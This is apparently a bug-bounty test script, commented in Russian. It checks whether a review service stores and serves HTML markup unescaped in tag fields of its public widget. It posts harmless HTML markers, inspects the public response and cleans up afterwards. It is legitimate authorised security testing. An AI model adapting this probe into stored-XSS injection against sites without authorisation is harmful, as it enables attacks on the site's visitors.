#!/usr/bin/env bash
# widget_tag_xss.sh — Шаг 12.5: stored XSS через noun/adj тега в ПУБЛИЧНОМ виджете.
#
# Обоснование: шаг 11 проверил XSS в тексте отзыва/имени, но тогда `tags` были null — теги
# не проверялись. Из main.js (7.7 МБ) установлено, что:
#   addTag(): r.append("ReviewTag[noun]",t); r.append("ReviewTag[adj]",n)   <- поля задаются нами
#   рендер:   ["#", (i||n||"").replace(/^#+_?/,"")]                        <- content выводится
# content сервер собирает из adj/noun ("#_<noun>", "#<adj>_"), т.е. наши данные попадают
# в публичный ответ виджета. Проверяем: (1) проходят ли HTML-символы, (2) отдаются ли они
# в публичный виджет БЕЗ экранирования.
#
# Payload безвредный (HTML-разметка, без JS) — сначала детектируем прохождение символов.
# Всё на СВОИХ объектах, откат через trap.
# Usage: bash _tools/widget_tag_xss.sh
set -u
cd "$(dirname "$0")/.." || exit 1
. _tools/envload.sh
H_BB="${BB_HEADER:-X-Bug-Bounty: Al_x_Pv}"
API="${API_BASE:-https://myreviews.dev/v1}"
JWT="${MR_ACC1_JWT:-}"
OUT="_session/_tmp/widget_tag_xss.txt"; W=/tmp/mrtagx; rm -rf "$W"; mkdir -p "$W"; : > "$OUT"
log(){ echo "$@" | tee -a "$OUT"; }

RID=13386107
FIRM=96978

sw(){ curl -s -m 30 -g -H "Authorization: Bearer $JWT" -H "$H_BB" "$API/review/$1" -o /dev/null -w '%{http_code}'; sleep 2; }

TAG_IDS=""; PUBLISHED=0; ROLLED=0
cleanup(){
  [ "$ROLLED" = "1" ] && return; ROLLED=1
  log ""; log "### ОТКАТ $(date -Is)"
  for t in $TAG_IDS; do
    C=$(curl -s -m 30 -g -X POST -H "Authorization: Bearer $JWT" -H "$H_BB" \
        -H 'Content-Length: 0' "$API/review/delete-tag?tag_id=$t" -o "$W/del_$t.json" -w '%{http_code}')
    log "    delete-tag?tag_id=$t -> $C : $(head -c 100 "$W/del_$t.json")"
    sleep 2
  done
  [ -z "$TAG_IDS" ] && log "    теги не созданы"
  if [ "$PUBLISHED" = "1" ]; then
    log "    hidden-switch -> $(sw "hidden-switch?id=$RID")"
    log "    spam-switch   -> $(sw "spam-switch?id=$RID")"
  fi
  log ""; log "### ФИНАЛЬНЫЙ КОНТРОЛЬ (ожидаем hidden=True, tags=null, widget=[])"
  curl -s -m 30 -g -H "Authorization: Bearer $JWT" -H "$H_BB" "$API/review/index?firm_id=$FIRM" -o "$W/final.json" -w '    review/index -> %{http_code}\n' | tee -a "$OUT"
  python3 - "$W/final.json" <<'PY' | tee -a "$OUT"
import json,sys
d=json.load(open(sys.argv[1],encoding='utf-8'))
for r in (d if isinstance(d,list) else (d.get('data') or [])):
    if isinstance(r,dict):
        print(f"      {r.get('id')}: hidden={r.get('hidden')} spam={r.get('is_spam')} tags={json.dumps(r.get('tags'),ensure_ascii=False)}")
PY
  sleep 2
  curl -s -m 30 -g -H "$H_BB" "$API/widget/get-reviews/$FIRM" -o "$W/fw.json" -w '    widget -> %{http_code}\n' | tee -a "$OUT"
  log "      body: $(head -c 120 "$W/fw.json")"
}
trap 'cleanup' EXIT INT TERM

log "=== TAG XSS TEST $(date -Is) ==="
log "отзыв $RID · фирма $FIRM"
log ""

log "### [0] публикуем свой отзыв"
PUBLISHED=1
log "    spam-switch   -> $(sw "spam-switch?id=$RID")"
log "    hidden-switch -> $(sw "hidden-switch?id=$RID")"

mk(){ # $1=field $2=value $3=file $4=label
  local CT
  CT=$(curl -s -m 30 -g -X POST -H "Authorization: Bearer $JWT" -H "$H_BB" \
    --data-urlencode "ReviewTag[$1]=$2" \
    "$API/review/create-tag?review_id=$RID" -o "$W/$3" -w '%{http_code}')
  log "    [$4] http=$CT"
  log "      body: $(head -c 400 "$W/$3")"
  local id
  id=$(python3 -c "
import json
try: d=json.load(open('$W/$3',encoding='utf-8'))
except Exception: raise SystemExit
def dig(o):
    if isinstance(o,dict):
        for k in ('id','tag_id'):
            if o.get(k): return o[k]
        for v in o.values():
            r=dig(v)
            if r: return r
    return None
print(dig(d) or '')" 2>/dev/null)
  [ -n "$id" ] && TAG_IDS="$TAG_IDS $id"
  log "      TAG_ID=${id:-?}"
  sleep 3
}

# Безвредный маркер: HTML-тег без JS. Если проходит — значит символы не фильтруются.
PL1='zz<b>mrx1</b>zz'
log ""
log "### [1] noun = HTML-маркер (без JS)"
mk noun "$PL1" tag1.json "noun-html"

log ""
log "### [2] публичный виджет БЕЗ JWT — как отдан тег"
curl -s -m 30 -g -H "$H_BB" "$API/widget/get-reviews/$FIRM" -o "$W/wr1.json" -w '    get-reviews -> %{http_code} size=%{size_download}\n' | tee -a "$OUT"
sleep 2

# Кавычки/угловые скобки — проверка на «полноценный» HTML-вектор
PL2='q"<i>mrx2</i>q'
log ""
log "### [3] noun = маркер с кавычкой и угловыми скобками"
mk noun "$PL2" tag2.json "noun-quote"

log ""
log "### [4] публичный виджет после второго маркера"
curl -s -m 30 -g -H "$H_BB" "$API/widget/get-reviews/$FIRM" -o "$W/wr2.json" -w '    get-reviews -> %{http_code} size=%{size_download}\n' | tee -a "$OUT"
sleep 2

log ""
log "=== РАЗБОР: проходят ли HTML-символы в публичный ответ ==="
python3 - "$W" "$PL1" "$PL2" <<'PY' | tee -a "$OUT"
import json, os, sys
W, pl1, pl2 = sys.argv[1], sys.argv[2], sys.argv[3]
def load(n):
    try: return json.load(open(os.path.join(W,n),encoding='utf-8'))
    except Exception as e: return {'__err__':str(e)}

for f, lbl, pl in (('wr1.json','после маркера 1',pl1), ('wr2.json','после маркера 2',pl2)):
    wr = load(f)
    raw = json.dumps(wr, ensure_ascii=False)
    pub = wr if isinstance(wr,list) else (wr.get('data') or [])
    print(f"\n--- {lbl} ---")
    for r in pub:
        if isinstance(r,dict):
            for t in (r.get('tags') or []):
                print(f"  тег id={t.get('id')} content={t.get('content')!r} "
                      f"adj={t.get('adj')!r} noun={t.get('noun')!r}")
    print(f"  >>> payload дословно в JSON: {'ДА' if pl in raw else 'НЕТ'}")
    print(f"  >>> '<b>' / '<i>' в JSON      : {'ДА' if ('<b>' in raw or '<i>' in raw) else 'НЕТ'}")
    print(f"  >>> HTML-экранирование (&lt;) : {'ДА' if '&lt;' in raw else 'НЕТ'}")

print("\n--- вердикт по серверной стороне ---")
r1 = json.dumps(load('wr1.json'), ensure_ascii=False)
r2 = json.dumps(load('wr2.json'), ensure_ascii=False)
if '<b>' in r1 or '<i>' in r2:
    print("СЕРВЕР ХРАНИТ И ОТДАЁТ HTML-СИМВОЛЫ БЕЗ ЭКРАНИРОВАНИЯ в публичном ответе.")
    print("Осталось проверить рендер в бандле виджета (index.js): textContent vs innerHTML.")
elif pl1 in r1 or pl2 in r2:
    print("payload присутствует дословно — символы не фильтруются.")
else:
    print("HTML-символы НЕ прошли (сервер отфильтровал/нормализовал) -> XSS через тег закрыт.")
PY

log ""
log "### cleanup..."